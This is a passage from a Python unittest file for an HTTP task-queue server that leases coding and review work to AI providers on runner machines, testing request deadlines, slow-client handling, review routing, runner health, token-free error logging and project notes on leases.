            sock.sendall(head)
            start = time.time()
            closed = False
            while time.time() - start < 15:
                try:
                    sock.sendall(b" ")  # one byte every 0.5 s keeps every single read under 1 s
                    ready, _, _ = select.select([sock], [], [], 0.5)
                    if ready and sock.recv(4096) == b"":
                        closed = True
                        break
                except (BrokenPipeError, ConnectionResetError):
                    closed = True
                    break
            self.assertTrue(closed, "a trickling client held the connection for 15 s")
            self.assertLess(time.time() - start, 8)
        self.assertEqual(self.srv.call("GET", "/v1/tasks", self.SUB)[0], 200)


class UploadDeadlineTest(ServerTest):
    """Issue #26: an upload carries a whole patch, so an authenticated POST on
    an upload route gets --upload-deadline (6 s here); every other request, and
    every anonymous one, stays on --request-deadline (2 s), with the 1 s
    per-read client timeout still bounding any single stall."""

    EXTRA = ("--client-timeout", "1", "--request-deadline", "2",
             "--upload-deadline", "6")

    def leased_attempt(self):
        code, _ = self.submit()
        self.assertEqual(code, 201)
        code, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.assertEqual(code, 200)
        return lease["attempt_id"]

    def post_head(self, path, length, token=None):
        head = "POST %s HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\n" % path
        if token is not None:
            head += "Authorization: Bearer %s\r\n" % token
        return (head + "Content-Length: %d\r\n\r\n" % length).encode()

    def send_slowly(self, head, body, pieces, gap=0.5, limit=30):
        """Send ``head``, then ``body`` in ``pieces`` parts ``gap`` seconds
        apart, so the request takes about pieces * gap seconds in total while
        every single read stays under the 1 s client timeout.

        Returns (bytes the server answered, whether it closed, elapsed)."""
        host, port = self.srv.base[len("http://"):].split(":")
        start = time.time()
        received = b""
        closed = False
        step = max(1, -(-len(body) // pieces))
        with socket.create_connection((host, int(port)), timeout=limit) as sock:
            sock.sendall(head)
            for offset in range(0, len(body), step):
                try:
                    sock.sendall(body[offset:offset + step])
                except (BrokenPipeError, ConnectionResetError):
                    closed = True
                    break
                ready, _, _ = select.select([sock], [], [], gap)
                if not ready:
                    continue
                try:
                    data = sock.recv(65536)
                except (ConnectionResetError, socket.timeout):
                    closed = True
                    break
                if not data:
                    closed = True
                    break
                received += data
                if b"\r\n\r\n" in received:  # the answer is complete enough
                    break
            while not closed and b"\r\n\r\n" not in received:
                if time.time() - start > limit:
                    break
                ready, _, _ = select.select([sock], [], [], 0.2)
                if not ready:
                    break
                try:
                    data = sock.recv(65536)
                except (ConnectionResetError, socket.timeout):
                    break
                if not data:
                    closed = True
                    break
                received += data
        return received, closed, time.time() - start

    def test_an_authenticated_upload_may_outlast_the_request_deadline(self):
        aid = self.leased_attempt()
        body = json.dumps(self.result_body()).encode()
        head = self.post_head("/v1/attempts/%s/result" % aid, len(body), self.VM)
        # About 4 s of body: past the 2 s request deadline, inside the 6 s one.
        received, _, elapsed = self.send_slowly(head, body, 8)
        self.assertGreater(elapsed, 3.0, "the test did not outlast --request-deadline")
        self.assertIn(b" 200 ", received.split(b"\r\n")[0] + b" ", received)
        self.assertEqual(self.task("x")["status"], "review_pending")

    def test_an_upload_past_the_upload_deadline_is_still_dropped(self):
        aid = self.leased_attempt()
        body = json.dumps(self.result_body()).encode()
        head = self.post_head("/v1/attempts/%s/result" % aid, len(body), self.VM)
        # About 8 s of body: past the 6 s upload deadline.
        received, closed, elapsed = self.send_slowly(head, body, 16)
        self.assertTrue(closed, "the server kept an over-long upload open")
        self.assertNotIn(b" 200 ", received)
        self.assertLess(elapsed, 9.0)
        self.assertEqual(self.task("x")["status"], "running")

    def test_other_routes_keep_the_request_deadline(self):
        code, _ = self.submit()
        self.assertEqual(code, 201)
        body = json.dumps({"providers": ["codex"]}).encode()
        head = self.post_head("/v1/lease", len(body), self.VM)
        # The same slow shape that the upload route got away with: this one is
        # cut off at --request-deadline, and the task stays queued.
        received, closed, elapsed = self.send_slowly(head, body, 8)
        self.assertTrue(closed, "a slow lease request was not dropped")
        self.assertNotIn(b" 200 ", received)
        self.assertLess(elapsed, 4.0)
        self.assertEqual(self.task("x")["status"], "queued")

    def test_an_unauthenticated_upload_keeps_the_request_deadline(self):
        aid = self.leased_attempt()
        body = json.dumps(self.result_body()).encode()
        head = self.post_head("/v1/attempts/%s/result" % aid, len(body))
        received, closed, elapsed = self.send_slowly(head, body, 8)
        self.assertTrue(closed, "an anonymous slow upload was not dropped")
        self.assertNotIn(b" 200 ", received)
        self.assertLess(elapsed, 4.0)
        self.assertEqual(self.task("x")["status"], "running")


class DeadlineExtensionTest(unittest.TestCase):
    """The upload window is built from these pieces; no socket needed."""

    def stream(self, started, deadline):
        class Sock:
            def settimeout(self, _seconds):
                pass

        return queue_server._DeadlineRFile(io.BytesIO(b"abcd"), Sock(), 1.0, deadline,
                                           started=started)

    def test_the_constants(self):
        self.assertEqual(queue_server.UPLOAD_REQUEST_DEADLINE, 300.0)
        self.assertEqual(queue_server.UPLOAD_ROUTES,
                         frozenset({"/v1/attempts/{id}/result",
                                    "/v1/attempts/{id}/review",
                                    "/v1/attempts/{id}/checkpoint",
                                    "/v1/attempts/{id}/limit", "/v1/tasks"}))

    def test_extend_deadline_lets_a_read_the_old_deadline_refused(self):
        now = time.monotonic()
        stream = self.stream(now - 10.0, now - 1.0)  # already expired
        with self.assertRaises(socket.timeout):
            stream.read1(4)
        stream.extend_deadline(60.0)
        self.assertEqual(stream.read1(4), b"abcd")

    def test_extend_deadline_never_narrows(self):
        now = time.monotonic()
        stream = self.stream(now - 10.0, now + 600.0)
        stream.extend_deadline(60.0)
        self.assertEqual(stream._deadline, now + 600.0)
        stream.extend_deadline(900.0)
        self.assertEqual(stream._deadline, now + 890.0)


class SelfReviewExportServerTest(ServerTest):
    """Task 4a2: the lease and the export say whether the review is a self-review."""
    EXTRA = ("--self-review", "vibe")

    def test_self_review_visible_in_lease_and_export(self):
        self.submit()
        _, w = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["vibe"]})
        self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/result", self.VM, self.result_body())
        _, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertIs(r["self_review"], True)
        body = {"verdict": "pass", "reason": "", "tree_id": TREE,
                "digest": hashlib.sha256(b"diff --git a b\n").hexdigest()}
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{r['attempt_id']}/review", self.VIVO, body)[0], 200)
        code, e = self.srv.call("GET", "/v1/tasks/x/export", self.SUB)
        self.assertEqual((code, e["self_review"]), (200, True))


class CancelConfirmServerTest(ServerTest):
    """Task 5a: cancel_confirmed on results, GET /v1/runners."""

    def test_cancel_confirmed_field(self):
        self.submit()
        _, w = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT, {"action": "cancel", "task_id": "x"})[0], 200)
        path = f"/v1/attempts/{w['attempt_id']}/result"
        self.assertEqual(self.srv.call("POST", path, self.VM, self.result_body(cancel_confirmed=1))[0], 400)
        code, body = self.srv.call("POST", path, self.VM, self.result_body(cancel_confirmed=True))
        self.assertEqual((code, body), (200, {"status": "cancelled"}))
        self.assertEqual(self.task("x")["cancel_confirmed"], True)

    def test_runners_endpoint(self):
        self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        code, runners = self.srv.call("GET", "/v1/runners", self.ACT)
        self.assertEqual(code, 200)
        self.assertEqual([r["runner"] for r in runners], ["vm"])
        self.assertEqual(self.srv.call("GET", "/v1/runners", self.SUB)[0], 200)
        self.assertEqual(self.srv.call("GET", "/v1/runners", self.VM)[0], 403)
        self.assertEqual(self.srv.call("GET", "/v1/runners")[0], 401)


class BenchesServerTest(ServerTest):
    """GET /v1/benches: the provider rate-limit benches still in force."""

    def benches(self, token=None):
        code, body = self.srv.call("GET", "/v1/benches", self.ACT if token is None else token)
        self.assertEqual(code, 200)
        return body["benches"]

    def test_benches_are_readable_by_every_role_and_expire(self):
        self.assertEqual(self.benches(), {})
        self.submit()
        _, w = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        until = time.time() + 600
        code, _ = self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/limit",
                                self.VM, {"until": until})
        self.assertEqual(code, 200)
        # submit, actions and runner tokens all read the same bench
        self.assertEqual(self.benches(), {"codex": until})
        self.assertEqual(self.benches(self.SUB), {"codex": until})
        self.assertEqual(self.benches(self.VM), {"codex": until})
        self.assertEqual(self.srv.call("GET", "/v1/benches")[0], 401)
        # a bench whose reset time already passed is not listed
        self.submit(task_id="y")
        _, past = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["vibe"]})
        code, _ = self.srv.call("POST", f"/v1/attempts/{past['attempt_id']}/limit",
                                self.VM, {"until": time.time() - 60})
        self.assertEqual(code, 400)
        vibe_until = time.time() + 600
        code, _ = self.srv.call("POST", f"/v1/attempts/{past['attempt_id']}/limit",
                                self.VM, {"until": vibe_until})
        self.assertEqual(code, 200)
        self.assertEqual(self.benches(), {"codex": until, "vibe": vibe_until})
        with contextlib.closing(
                sqlite3.connect(str(self.srv.tmp / "home" / "queue.db"))) as db:
            with db:
                db.execute(
                    "UPDATE provider_benches SET bench_until = ? WHERE provider = ?",
                    (time.time() - 60, "vibe"),
                )
        self.assertEqual(self.benches(), {"codex": until})


class RunnerHealthTest(ServerTest):
    """POST /v1/runners/health accepts and stores the optional machine-load keys."""

    def health(self, body, token=None):
        return self.srv.call("POST", "/v1/runners/health", token or self.VM, body)

    def runners(self):
        code, runners = self.srv.call("GET", "/v1/runners", self.ACT)
        self.assertEqual(code, 200)
        return {r["runner"]: r for r in runners}

    def test_health_with_all_machine_load_keys(self):
        code, body = self.health({
            "health": {"ok": True},
            "arch": "amd64",
            "mem_available_mb": 2048,
            "mem_total_mb": 16384,
            "load1": 2.5,
            "cpu_count": 16,
        })
        self.assertEqual((code, body), (200, {"ok": True}))
        vm = self.runners()["vm"]
        self.assertEqual(
            (vm["mem_available_mb"], vm["mem_total_mb"], vm["load1"], vm["cpu_count"]),
            (2048, 16384, 2.5, 16),
        )

    def test_health_without_machine_load_keys(self):
        code, _ = self.health({"health": {"ok": True}})
        self.assertEqual(code, 200)
        vm = self.runners()["vm"]
        for key in ("mem_available_mb", "mem_total_mb", "load1", "cpu_count"):
            self.assertIsNone(vm.get(key))  # omitted or null when never sent

    def test_health_unknown_key_is_still_400(self):
        code, body = self.health({"health": {"ok": True}, "bogus": 1})
        self.assertEqual(code, 400)
        self.assertEqual(body, {"error": "unknown keys"})

    def test_health_wrong_machine_load_types_are_400(self):
        for extra in ({"load1": "high"}, {"load1": True}, {"mem_available_mb": "lots"},
                      {"mem_available_mb": 1.5}, {"mem_total_mb": [1]}, {"cpu_count": 2.5},
                      {"cpu_count": "8"}):
            with self.subTest(**extra):
                body = {"health": {"ok": True}}
                body.update(extra)
                code, _ = self.health(body)
                self.assertEqual(code, 400)

    def test_health_needs_the_health_key(self):
        code, _ = self.health({"load1": 1.0})
        self.assertEqual(code, 400)


if __name__ == "__main__":
    unittest.main()


class AiServerTest(ServerTest):
    """Task 4c over HTTP: a task carries its worker/critic roles, and a review
    lease can be served on a provider the runner does not work on."""

    AI = {"worker": {"provider": "codex", "model": "deepseek-x", "effort": "high"},
          "critic": {"provider": "claude", "model": "sonnet", "effort": "medium"}}

    def candidate(self, ai=None):
        self.submit(ai=ai if ai is not None else self.AI)
        code, lease = self.srv.call("POST", "/v1/lease", self.VM,
                                    {"providers": ["codex"]})
        self.assertEqual((code, lease["kind"]), (200, "worker"))
        code, body = self.srv.call("POST",
                                   "/v1/attempts/%s/result" % lease["attempt_id"],
                                   self.VM, self.result_body())
        self.assertEqual(body, {"status": "review_pending"})
        return lease

    def test_submit_takes_an_attachment_and_returns_it(self):
        code, _ = self.submit(ai=self.AI)
        self.assertEqual(code, 201)
        task = self.task("x")
        self.assertEqual(task["ai"], self.AI)
        self.assertEqual(task["fallback_note"], "")

    def test_a_malformed_attachment_is_refused(self):
        for bad in ({"worker": "vibe"}, {"boss": {"provider": "vibe"}},
                    {"worker": {"provider": "vibe", "nope": 1}}, ["worker"], "vibe"):
            code, _ = self.submit(ai=bad)
            self.assertEqual(code, 400, bad)

    def test_the_lease_carries_the_roles_the_task_was_submitted_with(self):
        lease = self.candidate()
        self.assertEqual(lease["ai"]["worker"], self.AI["worker"])
        self.assertEqual(lease["ai"]["critic"], self.AI["critic"])
        self.assertEqual(lease["fallback_note"], "")
        # the review lease then names the pinned critic, which this runner only
        # offers in its review list
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO,
                                {"providers": ["vibe"],
                                 "review_providers": ["vibe", "claude"]})
        self.assertEqual((code, r["kind"], r["provider"]), (200, "review", "claude"))
        self.assertEqual(r["ai"]["critic"], self.AI["critic"])

    def test_a_review_only_runner_leases_reviews_and_never_work(self):
        self.candidate()
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO,
                                {"providers": [],
                                 "review_providers": ["vibe", "claude"]})
        self.assertEqual((code, r["provider"]), (200, "claude"))

    def test_an_old_runner_without_the_review_list_still_leases(self):
        # An older runner sends only ``providers``: its review half is that
        # same list, so a review pinned to vibe is still leased to it ...
        vibe_critic = {"worker": {"provider": "codex", "model": "deepseek-x",
                                  "effort": "high"},
                       "critic": {"provider": "vibe",
                                  "model": "mistral-large-4-0", "effort": "high"}}
        self.submit("old", ai=vibe_critic)
        code, lease = self.srv.call("POST", "/v1/lease", self.VM,
                                    {"providers": ["codex"]})
        self.assertEqual((code, lease["kind"]), (200, "worker"))
        code, _ = self.srv.call("POST",
                                "/v1/attempts/%s/result" % lease["attempt_id"],
                                self.VM, self.result_body())
        self.assertEqual(code, 200)
        self.assertEqual(self.task("old")["status"], "review_pending")
        code, review = self.srv.call("POST", "/v1/lease", self.VIVO,
                                     {"providers": ["vibe"]})
        self.assertEqual((code, review["kind"], review["provider"]),
                         (200, "review", "vibe"))
        self.assertEqual(review["fallback_note"], "")
        self.assertEqual(review["ai"]["critic"], vibe_critic["critic"])

        # ... while a task pinned to a claude critic is never silently handed
        # to a runner that only offers vibe: the review is simply not leased.
        self.candidate()
        code, body = self.srv.call("POST", "/v1/lease", self.VIVO,
                                   {"providers": ["vibe"]})
        self.assertEqual(code, 204, body)
        pending = self.task("x")
        self.assertEqual(pending["status"], "review_pending")
        self.assertEqual(pending["fallback_note"], "")

    def test_a_malformed_review_list_is_refused(self):
        for bad in ("vibe", [1], {"a": 1}, [""]):
            code, _ = self.srv.call("POST", "/v1/lease", self.VM,
                                    {"providers": ["codex"],
                                     "review_providers": bad})
            self.assertEqual(code, 400, bad)

    def test_an_empty_provider_pair_is_refused(self):
        code, _ = self.srv.call("POST", "/v1/lease", self.VM,
                                {"providers": [], "review_providers": []})
        self.assertEqual(code, 400)


class SwappableAIServerTest(ServerTest):
    """The AI roles over HTTP: an idle poll keeps a review-only provider, and the
    shipped worker=vibe + critic=claude defaults wait for Claude instead of
    being silently reviewed on another provider when Claude cannot take the
    review."""

    DEFAULT_AI = {"worker": {"provider": "vibe",
                             "model": "deepseek-v4-1-flash-1017",
                             "effort": "high"},
                  "critic": {"provider": "claude", "model": "sonnet",
                             "effort": "medium"}}

    def setUp(self):
        # A third runner: the writer, the reviewer and the runner that would
        # steal the review all have to be different machines.
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.SUB = "tok-submit-" + secrets.token_hex(16)
        self.ACT = "tok-actions-" + secrets.token_hex(16)
        self.VM = "tok-vm-" + secrets.token_hex(16)
        self.VIVO = "tok-vivo-" + secrets.token_hex(16)
        self.EDGE = "tok-edge-" + secrets.token_hex(16)
        doc = {"submit": [h(self.SUB)], "actions": [h(self.ACT)],
               "runners": {"vm": h(self.VM), "vivobook": h(self.VIVO),
                           "edge": h(self.EDGE)}}
        self.srv = Server(tmp.name, doc, lease_seconds=self.LEASE,
                          extra=self.EXTRA)
        self.addCleanup(self.srv.stop)
        self.srv.wait_listening()

    def runners(self):
        code, body = self.srv.call("GET", "/v1/runners", self.SUB)
        self.assertEqual(code, 200)
        return {entry["runner"]: entry for entry in body}

    def test_idle_polls_keep_the_review_only_provider(self):
        # vivobook can work on vibe and only review on claude.
        for _ in range(3):
            code, _ = self.srv.call("POST", "/v1/lease", self.VIVO,
                                    {"providers": ["vibe"],
                                     "review_providers": ["vibe", "claude"]})
            self.assertEqual(code, 204)
        self.assertEqual(sorted(self.runners()["vivobook"]["providers"]),
                         ["claude", "vibe"])
        # a claude review is pending, written by vm: vm does not steal it.
        self.submit(ai=self.DEFAULT_AI)
        code, work = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["vibe"]})
        self.assertEqual((code, work["provider"]), (200, "vibe"))
        self.srv.call("POST", f"/v1/attempts/{work['attempt_id']}/result", self.VM,
                      self.result_body())
        code, _ = self.srv.call("POST", "/v1/lease", self.VM,
                                {"providers": ["vibe"]})
        self.assertEqual(code, 204, "a runner without claude stole a claude review")
        code, review = self.srv.call("POST", "/v1/lease", self.VIVO,
                                     {"providers": ["vibe"],
                                      "review_providers": ["vibe", "claude"]})
        self.assertEqual((code, review["kind"], review["provider"]),
                         (200, "review", "claude"))
        self.assertEqual(review["fallback_note"], "")

    def test_the_shipped_defaults_wait_for_claude_instead_of_falling_back(self):
        # vivobook's claude check failed, so its review half carries vibe alone.
        self.submit(ai=self.DEFAULT_AI)
        code, work = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["vibe"]})
        self.assertEqual((code, work["provider"]), (200, "vibe"))
        self.srv.call("POST", f"/v1/attempts/{work['attempt_id']}/result", self.VM,
                      self.result_body())
        # The critic is pinned to claude: a vibe-only runner is refused the
        # review, with no note pretending it ran somewhere else.
        code, body = self.srv.call("POST", "/v1/lease", self.VIVO,
                                   {"providers": ["vibe"],
                                    "review_providers": ["vibe"]})
        self.assertEqual(code, 204, body)
        pending = self.task("x")
        self.assertEqual(pending["status"], "review_pending")
        self.assertEqual(pending["fallback_note"], "")
        # It waits, and is leased the moment a runner offering claude asks.
        code, review = self.srv.call("POST", "/v1/lease", self.EDGE,
                                     {"providers": ["vibe"],
                                      "review_providers": ["claude"]})
        self.assertEqual((code, review["kind"], review["provider"]),
                         (200, "review", "claude"))
        self.assertEqual(review["fallback_note"], "")
        self.assertEqual(review["ai"]["critic"], self.DEFAULT_AI["critic"])
        self.assertEqual(self.task("x")["status"], "reviewing")
        self.assertEqual(self.task("x")["fallback_note"], "")

    def test_an_agy_pin_matches_the_antigravity_runner(self):
        self.submit(ai={"worker": {"provider": "agy",
                                   "model": "Gemini Neon (High)",
                                   "effort": "high"}})
        code, work = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["antigravity"]})
        self.assertEqual((code, work["provider"]), (200, "antigravity"))
        self.assertEqual(work["ai"]["worker"]["provider"], "antigravity")

    def test_a_paused_runner_does_not_hold_a_review(self):
        self.submit(ai=self.DEFAULT_AI)
        code, work = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["vibe"]})
        self.srv.call("POST", f"/v1/attempts/{work['attempt_id']}/result", self.VM,
                      self.result_body())
        # vivobook says it is healthy and can review on claude: edge leaves the
        # review for it instead of falling back.
        self.srv.call("POST", "/v1/runners/health", self.VIVO,
                      {"health": {"ok": True}, "providers": ["vibe", "claude"]})
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.EDGE,
                                       {"providers": ["vibe"]})[0], 204)
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "pause_runner",
                                        "runner": "vivobook"})[0], 200)
        # a paused runner no longer holds the claude review -- and the review is
        # not silently given to vibe either: the task waits for claude.
        code, body = self.srv.call("POST", "/v1/lease", self.EDGE,
                                   {"providers": ["vibe"]})
        self.assertEqual(code, 204, body)
        pending = self.task("x")
        self.assertEqual(pending["status"], "review_pending")
        self.assertEqual(pending["fallback_note"], "")
        # it is leased the moment a healthy, unpaused claude runner is back
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "resume_runner",
                                        "runner": "vivobook"})[0], 200)
        code, review = self.srv.call("POST", "/v1/lease", self.VIVO,
                                     {"providers": ["vibe"],
                                      "review_providers": ["vibe", "claude"]})
        self.assertEqual((code, review["kind"], review["provider"]),
                         (200, "review", "claude"))
        self.assertEqual(review["fallback_note"], "")

    def test_an_unhealthy_runner_does_not_hold_a_review(self):
        self.submit(ai=self.DEFAULT_AI)
        code, work = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["vibe"]})
        self.srv.call("POST", f"/v1/attempts/{work['attempt_id']}/result", self.VM,
                      self.result_body())
        self.srv.call("POST", "/v1/runners/health", self.VIVO,
                      {"health": {"ok": False}, "providers": ["vibe", "claude"]})
        # an unhealthy runner does not hold the claude review, and nothing is
        # silently reviewed on vibe instead: the task waits for claude.
        code, body = self.srv.call("POST", "/v1/lease", self.EDGE,
                                   {"providers": ["vibe"]})
        self.assertEqual(code, 204, body)
        pending = self.task("x")
        self.assertEqual(pending["status"], "review_pending")
        self.assertEqual(pending["fallback_note"], "")
        # the review goes out as soon as the claude runner is healthy again
        self.srv.call("POST", "/v1/runners/health", self.VIVO,
                      {"health": {"ok": True}, "providers": ["vibe", "claude"]})
        code, review = self.srv.call("POST", "/v1/lease", self.VIVO,
                                     {"providers": ["vibe"],
                                      "review_providers": ["vibe", "claude"]})
        self.assertEqual((code, review["kind"], review["provider"]),
                         (200, "review", "claude"))
        self.assertEqual(review["fallback_note"], "")


class ConnectionResilienceTest(ServerTest):
    """Task: a polling burst must not show up as a client-side reset."""

    def test_listen_backlog_is_deep_enough_for_polling_bursts(self):
        # socketserver.TCPServer defaults to 5; the dashboard and three runners
        # polling at ~10 req/s overflow that and the kernel answers with a reset.
        self.assertGreaterEqual(queue_server.QueueHTTPServer.request_queue_size, 128)

    def test_a_burst_of_concurrent_pollers_is_all_served(self):
        workers = 32
        barrier = threading.Barrier(workers)
        lock = threading.Lock()
        results = []

        def poll():
            barrier.wait()
            try:
                code = self.srv.call("GET", "/v1/tasks", self.SUB)[0]
            except Exception as error:  # a refused/reset connection lands here
                code = repr(error)
            with lock:
                results.append(code)

        threads = [threading.Thread(target=poll) for _ in range(workers)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(60)
        self.assertEqual(len(results), workers)
        self.assertEqual(results, [200] * workers)

    def test_keep_alive_connection_still_answers_after_a_close_request(self):
        host, port = self.srv.base[len("http://"):].split(":")

        def read_response(sock, buffered=b""):
            data = buffered
            while b"\r\n\r\n" not in data:
                data += sock.recv(4096)
            head, _, body = data.partition(b"\r\n\r\n")
            length = 0
            for line in head.split(b"\r\n")[1:]:
                name, _, value = line.partition(b":")
                if name.strip().lower() == b"content-length":
                    length = int(value.strip())
            while len(body) < length:
                body += sock.recv(4096)
            return head, body[:length], body[length:]

        first = ("GET /v1/tasks HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer %s\r\n"
                 "Connection: keep-alive\r\n\r\n" % self.SUB).encode()
        second = ("GET /v1/runners HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer %s\r\n"
                  "Connection: close\r\n\r\n" % self.SUB).encode()
        with socket.create_connection((host, int(port)), timeout=15) as sock:
            sock.sendall(first)
            head, body, leftover = read_response(sock)
            self.assertIn(b" 200 ", head.split(b"\r\n")[0] + b" ")
            self.assertIn(b"Connection: keep-alive", head)
            self.assertIsInstance(json.loads(body.decode()), list)
            sock.sendall(second)
            head, body, _ = read_response(sock, leftover)
            self.assertIn(b" 200 ", head.split(b"\r\n")[0] + b" ")
            self.assertIn(b"Connection: close", head)
            self.assertIsInstance(json.loads(body.decode()), list)
            self.assertEqual(sock.recv(4096), b"")  # the server closed, cleanly


class HandleErrorLogTest(unittest.TestCase):
    """handle_error must say what failed without ever saying what was asked."""

    SECRET = "tok-secret-" + secrets.token_hex(8)

    def server(self):
        return object.__new__(queue_server.QueueHTTPServer)

    def capture(self, thunk):
        out = io.StringIO()
        with contextlib.redirect_stderr(out):
            thunk()
        return out.getvalue()

    def test_logs_only_the_exception_type_name(self):
        server = self.server()

        def boom():
            try:
                raise ConnectionResetError(
                    104, "Connection reset by peer: /v1/tasks?token=" + self.SECRET)
            except ConnectionResetError:
                server.handle_error(object(), ("127.0.0.1", 5555))

        text = self.capture(boom)
        self.assertEqual(len(text.splitlines()), 1)
        self.assertIn("ConnectionResetError", text)
        for noise in (self.SECRET, "/v1/tasks", "Errno", "Traceback",
                      "reset by peer", "127.0.0.1"):
            self.assertNotIn(noise, text)

    def test_another_exception_class_is_named_the_same_way(self):
        server = self.server()

        def boom():
            try:
                raise BrokenPipeError(32, "Broken pipe while writing " + self.SECRET)
            except BrokenPipeError:
                server.handle_error(object(), ("127.0.0.1", 5555))

        text = self.capture(boom)
        self.assertEqual(len(text.splitlines()), 1)
        self.assertIn("BrokenPipeError", text)
        self.assertNotIn(self.SECRET, text)
        self.assertNotIn("Broken pipe", text)

    def test_no_active_exception_is_still_one_safe_line(self):
        text = self.capture(lambda: self.server().handle_error(object(), ("127.0.0.1", 1)))
        self.assertEqual(len(text.splitlines()), 1)
        self.assertFalse(text.lstrip().startswith("Traceback"))


class ShortTaskNameServerTest(ServerTest):
    """``short_name`` (and its ``title`` spelling) over HTTP."""

    def test_a_submit_carries_the_short_name_back_on_both_payloads(self):
        code, _ = self.submit(short_name="panel-wrap")
        self.assertEqual(code, 201)
        self.assertEqual(self.task("x")["short_name"], "panel-wrap")
        code, tasks = self.srv.call("GET", "/v1/tasks", self.SUB)
        self.assertEqual(code, 200)
        self.assertEqual([task["short_name"] for task in tasks], ["panel-wrap"])

    def test_title_is_the_same_field(self):
        code, _ = self.submit(title="  panel  wrap ")
        self.assertEqual(code, 201)
        self.assertEqual(self.task("x")["short_name"], "panel wrap")

    def test_a_task_without_one_still_carries_the_field(self):
        self.submit()
        self.assertTrue(self.task("x")["short_name"].startswith("sandbox:"))

    def test_a_malformed_short_name_is_refused(self):
        for bad in (1, True, ["panel"], {"a": 1}):
            code, body = self.submit(short_name=bad)
            self.assertEqual(code, 400, body)
            self.assertIn("short_name", body["error"])

    def test_an_over_long_name_is_capped_not_refused(self):
        code, _ = self.submit(short_name="x" * 500)
        self.assertEqual(code, 201)
        self.assertEqual(len(self.task("x")["short_name"]), 80)


class NotesLeaseServerTest(ServerTest):
    """A work lease carries the fleet notes of its project.

    The notes live on this machine, outside every repository, and are read
    fresh for each lease: nothing is stored in the queue database, so an edit
    is on the very next task and on every retry.
    """

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.notes_home = Path(tmp.name) / "notes-home"
        self.EXTRA = ("--notes-home", str(self.notes_home))
        super().setUp()

    def note(self, scope, text):
        fleet_notes.write_notes(self.notes_home, scope, text)

    def projects(self, doc):
        self.notes_home.mkdir(parents=True, exist_ok=True)
        (self.notes_home / "projects.json").write_text(json.dumps(doc))

    def lease(self, runner=None, providers=("codex",), review_providers=()):
        """A work lease: the review half is switched off so it is unambiguous."""
        code, lease = self.srv.call("POST", "/v1/lease", runner or self.VM,
                                    {"providers": list(providers),
                                     "review_providers": list(review_providers)})
        self.assertEqual(code, 200, lease)
        return lease

    def test_a_work_lease_carries_the_global_and_the_project_notes(self):
        self.note("global", "NOTES-SENTINEL run the full suite.")
        self.note("sandbox", "NOTES-SENTINEL sandbox needs sqlite3.")
        self.assertEqual(self.submit()[0], 201)
        lease = self.lease()
        self.assertEqual(lease["kind"], "worker")
        self.assertIn("## Global Fleet Notes (all projects)", lease["notes"])
        self.assertIn("run the full suite.", lease["notes"])
        self.assertIn("## Project Notes (sandbox)", lease["notes"])
        self.assertIn("sandbox needs sqlite3.", lease["notes"])
        # nothing was copied into the queue database
        self.assertNotIn(b"NOTES-SENTINEL", (self.srv.tmp / "home" / "queue.db").read_bytes())

    def test_a_sub_repo_task_gets_its_parent_project_notes(self):
        self.projects({"projects": [
            {"name": "hami", "repos": [{"name": "hami-dcu-exporter"},
                                       {"name": "hami-core"}]},
        ]})
        self.note("hami", "NOTES-SENTINEL build with DCU=1.")
        self.assertEqual(self.submit(project="hami-dcu-exporter")[0], 201)
        lease = self.lease()
        self.assertEqual(lease["project"], "hami-dcu-exporter")
        self.assertIn("## Project Notes (hami)", lease["notes"])
        self.assertIn("build with DCU=1.", lease["notes"])

    def test_no_note_means_no_notes_key_at_all(self):
        self.note("global", "")
        self.note("sandbox", "")
        self.assertEqual(self.submit()[0], 201)
        lease = self.lease()
        self.assertEqual(lease["kind"], "worker")
        self.assertNotIn("notes", lease)

    def test_another_projects_note_is_not_attached(self):
        self.note("elsewhere", "NOTES-SENTINEL another project only.")
        self.assertEqual(self.submit()[0], 201)
        self.assertNotIn("notes", self.lease())

    def test_an_edited_note_reaches_the_next_lease_at_once(self):
        self.note("sandbox", "NOTES-SENTINEL first version.")
        self.submit("a")
        first = self.lease()
        self.assertIn("first version.", first["notes"])
        code, _ = self.srv.call("POST", "/v1/attempts/%s/result" % first["attempt_id"],
                                self.VM, self.result_body())
        self.assertEqual(code, 200)
        self.note("sandbox", "NOTES-SENTINEL second version.")
        self.submit("b")
        second = self.lease()
        self.assertIn("second version.", second["notes"])
        self.assertNotIn("first version.", second["notes"])

    def test_a_review_lease_carries_no_notes(self):
        self.note("global", "NOTES-SENTINEL run the full suite.")
        self.submit()
        work = self.lease()
        self.assertIn("run the full suite.", work["notes"])
        code, _ = self.srv.call("POST", "/v1/attempts/%s/result" % work["attempt_id"],
                                self.VM, self.result_body())
        self.assertEqual(code, 200)
        code, review = self.srv.call("POST", "/v1/lease", self.VIVO,
                                     {"providers": ["codex"],
                                      "review_providers": ["claude"]})
        self.assertEqual((code, review["kind"]), (200, "review"))
        self.assertNotIn("notes", review)

